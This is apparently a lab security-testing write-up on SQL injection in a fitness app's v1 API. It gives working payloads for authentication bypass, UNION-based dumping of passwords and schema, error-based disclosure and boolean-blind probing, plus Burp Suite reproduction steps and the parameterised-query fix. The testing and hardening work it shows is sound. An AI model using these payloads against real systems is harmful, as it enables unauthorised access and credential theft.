# 02 — SQL injection testing

Three SQL injection flaws were found in the v1 API. Each is shown below with
the payload, the observed response, and how to reproduce it in Burp. Payload
list: [`../scripts/payloads/sqli.txt`](../scripts/payloads/sqli.txt).
Automated with [`../scripts/test_sqli.py`](../scripts/test_sqli.py).

## Root cause

The v1 endpoints build SQL by string formatting:

```python
query = (f"SELECT id, username, role FROM users "
         f"WHERE username = '{username}' AND password = '{password}'")
```

The input is never separated from the query, so a quote breaks out of the
string literal and the rest of the payload is parsed as SQL.

---

## SQLi-1 — Authentication bypass

**Endpoint:** `POST /api/v1/login`

**Payload**
```json
{ "username": "admin'--", "password": "anything" }
```
`--` comments out the password check.

**Observed response** (`200 OK`)
```json
{"message": "login successful",
 "user": {"id": 1, "role": "admin", "username": "admin"},
 "token": "fake-jwt-for-admin"}
```
Logged in as `admin` with no password. `' OR 1=1--` also succeeds.

---

## SQLi-2 — UNION-based data & schema extraction

**Endpoint:** `GET /api/v1/workouts/search?activity=...`

**Payload (dump users)**
```
running' UNION SELECT id,username,password,email FROM users--
```
**Observed (excerpt)** — passwords leak through the workout columns:
```json
{"results":[{"id":1,"activity":"admin","duration_min":"Adm1n!FitTrack","calories":"admin@fittrack.local"}, ...]}
```

**Payload (dump schema)**
```
nope' UNION SELECT 1,name,sql,4 FROM sqlite_master--
```
Returns table names and `CREATE` statements.

---

## SQLi-3 — Error-based disclosure

**Endpoint:** `GET /api/v1/workouts/search?activity=running'`

A lone quote returns a verbose DB error that leaks the live query (`500`):
```json
{"error": "unrecognized token: ...", "query": "SELECT ... WHERE activity = 'running''"}
```

---

## SQLi-4 — Boolean-blind (numeric)

**Endpoint:** `GET /api/v1/workouts/<id>`

| Payload | Response | Meaning |
|---------|----------|---------|
| `1 AND 1=1` | `200` + row | condition true |
| `1 AND 1=2` | `404` | condition false |
| `1 OR 1=1` | `200` + row | condition true |

The status flips with the truth of the injected condition — a blind oracle for
extracting data one character at a time.

---

## Reproduce in Burp Suite

**Repeater** — send `POST /api/v1/login`, set the body to
`{"username":"admin'--","password":"x"}`, click *Send*, confirm a `200` with a
token.

**Intruder** — send the same request to Intruder, mark the username value as the
payload position (`§...§`), attack type **Sniper**, load
[`../scripts/payloads/sqli.txt`](../scripts/payloads/sqli.txt), and sort results
by status/length: bypass payloads return `200` (longer body, contains `token`);
failures return `401`.

## Hardened result (v2)

Every payload above returns `400 Bad Request` against `/api/v2/*`. Fix:
parameterised queries (`?` placeholders), an allow-list for `activity`, a typed
route converter `<int:id>`, and username validation. See
[`week-6-report.md`](week-6-report.md) F-01–F-04.
